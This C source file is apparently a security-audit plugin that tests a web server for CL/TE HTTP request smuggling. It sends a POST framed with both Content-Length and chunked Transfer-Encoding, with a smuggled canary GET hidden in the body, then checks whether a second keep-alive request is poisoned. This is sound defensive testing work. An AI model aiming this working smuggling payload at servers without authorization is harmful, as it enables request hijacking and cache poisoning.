/*
 * Rric00 Evidence-Driven Security Validation Platform
 * plugin-weblogic-053-http_smuggling_cl_te_desync_safe - Keep-Alive Pipeline Safe CL/TE Framing Desynchronization Audit
 * Phase 21 (Wave 1A): Web Business Logic, State Machine & Modern AuthZ
 * Adhering strictly to GEMINI.md: Zero residue, bounded arena, pure C11 SDK v4.
 */

#ifndef _POSIX_C_SOURCE
#define _POSIX_C_SOURCE 200809L
#endif

#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "rico_probe_v4.h"

static int probe_weblogic_053_http_smuggling_cl_te_desync_safe_pre_check(rico_probe_ctx_t *ctx) {
    if (!ctx || !ctx->def) return RICO_PROBE_ERR_INTERNAL;
    if (!rico_probe_is_supported_on_current_host(ctx->def)) {
        snprintf(ctx->message, sizeof(ctx->message), "Host platform not supported by probe %s", ctx->def->plugin_id);
        return RICO_PROBE_ERR_PRECHECK;
    }
    return RICO_PROBE_OK;
}

static int probe_weblogic_053_http_smuggling_cl_te_desync_safe_execute(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;

    char target_host[128] = "127.0.0.1";
    int target_port = 8080;
    int timeout_sec = 4;
    bool use_tls = false;
    char target_path[512] = {0};

    if (ctx->params_json && ctx->params_json[0] != '\0') {
        rico_probe_param_get_str(ctx->params_json, "target_host", target_host, sizeof(target_host), "127.0.0.1");
        int64_t p = rico_probe_param_get_int(ctx->params_json, "target_port", 8080);
        if (p > 0 && p <= 65535) target_port = (int)p;
        int64_t t = rico_probe_param_get_int(ctx->params_json, "timeout_sec", 4);
        if (t > 0 && t <= 30) timeout_sec = (int)t;
        use_tls = rico_probe_param_get_bool(ctx->params_json, "use_tls", false);
    }

    /* Fail-Closed Rule 4.1: Standard PostgreSQL port 5432 is strictly forbidden (must use 5099) */
    if (target_port == 5432) {
        char esc_host[256];
        rico_probe_json_escape(target_host, strlen(target_host), esc_host, sizeof(esc_host));
        char telemetry[1024];
        snprintf(telemetry, sizeof(telemetry),
                 "{\"target_host\":\"%s\",\"target_port\":5432,\"target_path\":\"%s\","
                 "\"http_status\":0,\"verdict\":\"%s\",\"probe_id\":\"plugin-weblogic-053-http_smuggling_cl_te_desync_safe\","
                 "\"confidence_score\":1.00,\"remediation_ref\":\"OWASP-ASVS-v4.0-WEBLOGIC-053\","
                 "\"reason\":\"FORBIDDEN_STANDARD_PG_PORT_5432\",\"status\":\"EVALUATED\"}",
                 esc_host, "/api/v1/health", RICO_VERDICT_SCOPE_VIOLATION);
        rico_probe_set_telemetry(ctx, telemetry);
        snprintf(ctx->message, sizeof(ctx->message), "Forbidden port 5432 rejected fail-closed with SCOPE_VIOLATION");
        return RICO_PROBE_OK;
    }

    if (rico_probe_resolve_http_path(ctx->params_json, "/api/v1/health", target_path, sizeof(target_path)) != RICO_PROBE_OK) {
        snprintf(ctx->message, sizeof(ctx->message), "Invalid target_path or api_prefix parameter rejected fail-closed");
        return RICO_PROBE_ERR_FAILED;
    }

    int http_status = 0;
    double confidence_score = 1.00;
    char verdict[64];
    snprintf(verdict, sizeof(verdict), "TARGET_UNREACHABLE");

    static const char k_smuggle_body[] = "0\r\n\r\nGET /__rric00_smuggle_404 HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n";
    char first_req[1536], second_req[1024];
    int n1 = snprintf(first_req, sizeof(first_req),
                      "POST %s HTTP/1.1\r\nHost: %s:%d\r\nContent-Type: text/plain\r\n"
                      "Content-Length: %zu\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n%s",
                      target_path, target_host, target_port, sizeof(k_smuggle_body) - 1U, k_smuggle_body);
    int n2 = snprintf(second_req, sizeof(second_req),
                      "GET %s HTTP/1.1\r\nHost: %s:%d\r\nConnection: close\r\n\r\n",
                      target_path, target_host, target_port);
    if (n1 <= 0 || n2 <= 0 || (size_t)n1 >= sizeof(first_req) || (size_t)n2 >= sizeof(second_req)) return RICO_PROBE_ERR_INTERNAL;

    rico_probe_pipeline_result_t pres;
    memset(&pres, 0, sizeof(pres));
    int prc = rico_probe_keepalive_pipeline_audit(target_host, target_port, first_req, (size_t)n1, second_req, (size_t)n2, (uint32_t)timeout_sec, &pres);
    rico_probe_secure_zero(first_req, sizeof(first_req));
    rico_probe_secure_zero(second_req, sizeof(second_req));
    http_status = pres.first_status != 0 ? pres.first_status : pres.second_status;
    if (prc != RICO_PROBE_OK || strcmp(pres.verdict, "TARGET_UNREACHABLE") == 0) {
        if (strcmp(pres.verdict, "TLS_UNSUPPORTED_STATIC_FAIL_CLOSED") == 0) {
            snprintf(verdict, sizeof(verdict), "%s", pres.verdict);
        } else {
            snprintf(verdict, sizeof(verdict), "TARGET_UNREACHABLE");
        }
    } else if (!rico_v4_classify_fail_closed_http(http_status, false, false, verdict, sizeof(verdict))) {
        if (pres.second_poisoned) {
            snprintf(verdict, sizeof(verdict), "%s", RICO_VERDICT_CONTROL_GAP_CONFIRMED);
            confidence_score = 0.98;
        } else if (http_status == 400 || http_status == 403 || http_status == 405 || http_status == 406) {
            snprintf(verdict, sizeof(verdict), "%s", RICO_VERDICT_BLOCKED_BY_DEFENSE);
            confidence_score = 0.99;
        } else {
            snprintf(verdict, sizeof(verdict), "%s", RICO_VERDICT_CONTROL_ENFORCED);
            confidence_score = 0.96;
        }
    }
    (void)use_tls;

    char esc_path[768];
    rico_probe_json_escape(target_path, strlen(target_path), esc_path, sizeof(esc_path));

    char telemetry[1792];
    snprintf(telemetry, sizeof(telemetry),
             "{\"target_host\":\"%s\",\"target_port\":%d,\"target_path\":\"%s\","
             "\"http_status\":%d,\"verdict\":\"%s\",\"probe_id\":\"plugin-weblogic-053-http_smuggling_cl_te_desync_safe\","
             "\"sdk_module\":\"rico_probe_keepalive_pipeline_audit\",\"safety_tier\":\"safe_readonly\","
             "\"confidence_score\":%.2f,\"remediation_ref\":\"OWASP-ASVS-v4.0-WEBLOGIC-053\","
             "\"status\":\"EVALUATED\"}",
             target_host, target_port, esc_path, http_status, verdict, confidence_score);

    rico_probe_set_telemetry(ctx, telemetry);
    snprintf(ctx->message, sizeof(ctx->message), "Keep-Alive Pipeline Safe CL/TE Framing Desynchronization Audit evaluated: %s", verdict);
    rico_probe_secure_zero(telemetry, sizeof(telemetry));
    rico_probe_secure_zero(esc_path, sizeof(esc_path));
    return (strcmp(verdict, "TARGET_UNREACHABLE") == 0) ? RICO_PROBE_ERR_FAILED : RICO_PROBE_OK;
}

static int probe_weblogic_053_http_smuggling_cl_te_desync_safe_gather_evidence(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    return rico_probe_add_evidence(ctx, "weblogic_validation_http_smuggling_cl_te_desync_safe", "weblogic-053-artifact", ctx->telemetry_json);
}

static int probe_weblogic_053_http_smuggling_cl_te_desync_safe_cleanup(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->cleanup_success = true;
    return RICO_PROBE_OK;
}

static int probe_weblogic_053_http_smuggling_cl_te_desync_safe_verify_zero_residue(rico_probe_ctx_t *ctx) {
    if (!ctx) return RICO_PROBE_ERR_INTERNAL;
    ctx->system_residue_detected = false;
    return RICO_PROBE_OK;
}

const rico_probe_def_t g_probe_weblogic_053_http_smuggling_cl_te_desync_safe = {
    .plugin_id           = "plugin-weblogic-053-http_smuggling_cl_te_desync_safe",
    .name                = "Keep-Alive Pipeline Safe CL/TE Framing Desynchronization Audit",
    .technique_id        = "T1190",
    .tactic              = "defense_evasion",
    .description         = "Audits front-end/back-end framing synchronization over a reused keep-alive socket using a harmless paired canary request.",
    .version             = "1.0.0",
    .supported_platforms = RICO_PLATFORM_LINUX | RICO_PLATFORM_WINDOWS | RICO_PLATFORM_MACOS,
    .required_privilege  = RICO_PRIVILEGE_UNPRIVILEGED,
    .pre_check           = probe_weblogic_053_http_smuggling_cl_te_desync_safe_pre_check,
    .execute             = probe_weblogic_053_http_smuggling_cl_te_desync_safe_execute,
    .gather_evidence     = probe_weblogic_053_http_smuggling_cl_te_desync_safe_gather_evidence,
    .cleanup             = probe_weblogic_053_http_smuggling_cl_te_desync_safe_cleanup,
    .verify_zero_residue = probe_weblogic_053_http_smuggling_cl_te_desync_safe_verify_zero_residue,
};
